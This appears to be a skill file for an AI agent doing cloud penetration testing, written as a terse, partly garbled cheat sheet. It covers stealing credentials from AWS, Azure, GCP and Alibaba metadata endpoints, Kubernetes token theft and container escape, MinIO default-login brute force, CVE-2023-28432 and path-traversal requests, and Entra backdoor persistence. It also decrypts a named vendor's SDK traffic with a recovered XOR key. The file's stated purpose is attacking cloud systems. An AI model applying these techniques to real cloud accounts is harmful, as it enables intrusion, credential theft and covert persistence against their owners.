---
name: cloud-attack-methods
description: >-
  Cloud Attack:MetadataAPI,S3/K8s,AWS/Azure/GCPIdentity privilege escalation,MinIOmatrix,Alibaba CloudFC,ChengZi SDKDecrypt.Use when attacking cloud metadata, IAM, K8s, MinIO, Aliyun FC, or cloud post-ex.
metadata:
  tags: [Penetration testing, penetration-testing, red team]
---

## Cloud Attack Techniques

```
=== Cloud ===
MetadataAPI: AWS 169.254.169.254/latest/meta-data/iam/ | Azure -H Metadata:true | GCP metadata.google.internal | Alibaba Cloud100.100.100.200
Object storage: aws s3 ls --no-sign-request | K8s: /var/run/secrets/.../token → api/v1takesecrets/exec pods → cluster-admin
🚨Cloud Identity Attacks(Obtainedkey/tokenPost-exploitation privilege escalation and lateral movement):
  AWS: enumerate-iam/cloudfox/ScoutSuiteEnumerate privileges → pacuAuto-findprivesc(iam:PassRole+lambda/ec2/glueetc.18+item) | STS AssumeRoleCross-account | LambdaSteal secrets from environment variables
  Azure/Entra: roadtools(roadrecon dumptenant)/AADInternals | Device code/Refresh token | Managed Identity IMDSstealtoken | Automation Runbook RCE | Key VaultRead key
  EntraPost-exploitation: GraphRunner(Graph APIenumerate/Search emails/Plant a backdoorApp) | Service principal plus credentials(Stealthy persistence) | Dynamic group abuse | PRTLateral Movement Exfiltration
  GCP: Service accounttoken(metadata) | serviceAccountTokenCreator/actAsprivilege escalation | gcloudenumerate
🚨K8sDeep dive(Gain cluster network access/pod): kubelet 10250Unauthorized(/podsenumerate,/execEnter any container) | etcd 2379No-auth full readsecrets | API Serveranonymous | RBACprivilege escalationSA(kubectl auth can-i --list) | PrivilegepodHost escape | CloudK8sgrabnodeidentity→IMDS
🚨MinIOAttack Matrix:
  fingerprint: Server: MinIO | /minio/health/live → 200(Emptybody) | /minio/health/cluster → 200 | 9000(API)+9001(Console)
  Consolebrute force: POST http://IP:9001/api/v1/login body={"accessKey":"minioadmin","secretKey":"minioadmin"} | 403="invalid Login"
  STS API: POST /?Action=AssumeRoleWithWebIdentity&Version=2011-06-15&WebIdentityToken=JWT → needJWT providerConfiguration
  CVE-2023-28432: POST /minio/health/cluster?verify (Information disclosure,Return environment variables containingMINIO_SECRET_KEY)
  CVE-2023-28434: Path Traversal /bucket/..%2F..%2Fetc/passwd → XMinioInvalidResourceName(Not usable if patched)
  Anonymous access: GET /bucket-name/ → ListBucket(200)=Anonymous read | PUT /bucket/file → AccessDenied(403)=Anonymous writes disabled
  Upload bypass: Application layersignverifydirParameter accepted but not validated→Arbitrary writebucket(signVerification onlycid+et+ogdoes not includedir)
  Extension bypass: .jsp;.jpg / .jsp%00.jpg Bypass application blacklist butMinIOStored as static file(image/jpeg)Do not execute
🚨Alibaba CloudFCfunction(fcapp.run)enumerate:
  Identify: URLContains *.cn-{region}.fcapp.run → Alibaba Cloud Function Compute(Serverless)
  feature: POSTreturn"unauthorized method 'POST'"(405) = Accept onlyGET | 200+{"code":200,"msg":"Forbidden"} = Path exists but parameters are missing
  exploit: GET /{path}/{id}.html → 302Redirect leaks realCDNDomain+auth_keysignatureURL(exposeCDNDomain/bucketstructure/Signature algorithm)
  enumerate: Different path prefixes correspond to differentAPP(/mkzavakx/ vs /kpqwbcoq/) | InvalidID→302toqzone.qq.com/404.html(fallback)
  Path Traversal: FCCorrect normalization(../Invalid),But different values can still be enumeratedfunctionpath
  CDN auth_key(KunlunCDN kunlunaq.com): format=timestamp-rand-uid-md5(uri-timestamp-rand-uid-privatekey) → Cracking requiresprivatekey | x-tengine-errorexpose"denied by req auth"
  FC→CDNchain: FCFunction generation signatureURL→kunlun/kijwsks.com CDNDownload | refererImpersonating Baidu(mo.baidu.com)
🚨Chengzi Jianzhan(ChengZi SDK)decrypt:
  Initialization: POST https://random.d3504.cn/init3 body={appkey,channelCode,...} → Encrypted response(base64)
  decrypt: Single byteXOR key=0x96 → JSON(channelCode/fuDownloadURL/csutrackURL/phInstallation packagehash)
  d3504.cnviaCloudflare+Alibaba CloudDDoSProtection(aliyunddos)+KunlunCDN(kunlunaq.com) → Defense in depth
  key: fufield=realAPKDownloadFCfunctionURL(may differ from landing pageregion!) | csu=Click tracking callbackURL
```
